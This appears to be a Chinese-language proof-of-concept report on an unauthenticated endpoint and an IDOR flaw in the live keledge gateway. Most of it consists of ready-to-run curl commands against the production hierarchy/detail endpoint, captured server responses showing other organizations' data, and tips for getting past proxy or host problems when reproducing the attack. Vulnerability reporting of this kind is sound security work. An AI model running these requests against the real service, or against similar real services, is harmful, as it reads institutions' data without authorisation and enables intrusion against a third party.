# 可知平台（keledge）Gateway hierarchy/detail 免签名未授权读取 + organizationId 水平越权(IDOR)

## 前置条件
- 无需任何账号 / 登录态 / Cookie。
- 无需 AppId、无需 Token、无需签名参数 —— 该端点是全网关唯一跳过「AppId+签名」校验的接口（其余 /v1/api/* 无签名均被拦，返回 Code:14 `AppId不能小于等于0`）。
- 目标：`https://gateway.keledge.com/transfer/v1/api/hierarchy/detail`，SNI/Host 必须为 `gateway.keledge.com`。

## 请求 / 命令

### 1) 免签名读取默认机构体系
```bash
curl -s "https://gateway.keledge.com/transfer/v1/api/hierarchy/detail"
```

### 2) organizationId 水平越权读取任意机构
```bash
curl -s "https://gateway.keledge.com/transfer/v1/api/hierarchy/detail?organizationId=981483"
```

### 3) 无效 organizationId 对照（证明 organizationId 是真实查询键）
```bash
curl -s "https://gateway.keledge.com/transfer/v1/api/hierarchy/detail?organizationId=1"
```

### 4) 对照组（证明该端点确实跳过签名，其余端点不行）
```bash
curl -s "https://gateway.keledge.com/transfer/v1/api/organization/list"
# → {"Success":false,"Code":14,"Description":"AppId不能小于等于0"}
```

## 判据
- 端点 1/2：HTTP 200，`Success:true`、`Code:200`，`Data` 含 `Id / Name / ExternalId / OrganizationId / Category`（学科分类树，默认机构 140 项，越权机构 142 项）。
- 端点 2 返回的 `Id/Name/ExternalId/Category` 与默认机构不同 ⇒ 水平越权成立。
- 端点 3：`Success:false`、`Code:22`、`Description:未找到相关体系信息` ⇒ organizationId 是真实查询参数，排除「公开固定数据」。
- 端点 4：`Code:14` ⇒ 其余端点均校验 AppId，反衬 hierarchy/detail 的免签名特性。

## 实测回显（2026-11-11，平台工作机，出口 195.72.191.110）
```
GET /transfer/v1/api/hierarchy/detail
→ HTTP/1.1 200 OK  Content-Type: application/json
  {"Success":true,"Code":200,"Data":{"Id":42274164,"ExternalId":"CU-981483-v1.0","Title":"访客","Name":"CU-981483","OrganizationId":43109717,"Category":[...140项]}}

GET /transfer/v1/api/hierarchy/detail?organizationId=981483
→ HTTP/1.1 200 OK
  {"Success":true,"Code":200,"Data":{"Id":3740454,"Name":"CU-00000","ExternalId":"CU-00000-v1.0","OrganizationId":981483,"Category":[...142项]}}

GET /transfer/v1/api/hierarchy/detail?organizationId=1
→ {"Success":false,"Code":22,"Description":"未找到相关体系信息","Data":null}

GET /transfer/v1/api/organization/list
→ {"Success":false,"Code":14,"Description":"AppId不能小于等于0"}
```

## 失败常见原因
- SNI/Host 不是 `gateway.keledge.com` → 被 CDN/网关拦截或返回非目标内容。
- 网络出网被代理/防火墙影响 → 用 `--noproxy '*'` 直连或走平台代理出口。
- 某 organizationId 无数据时返回 Code:22 属正常（不是漏洞失效），换一个有效 organizationId 即可。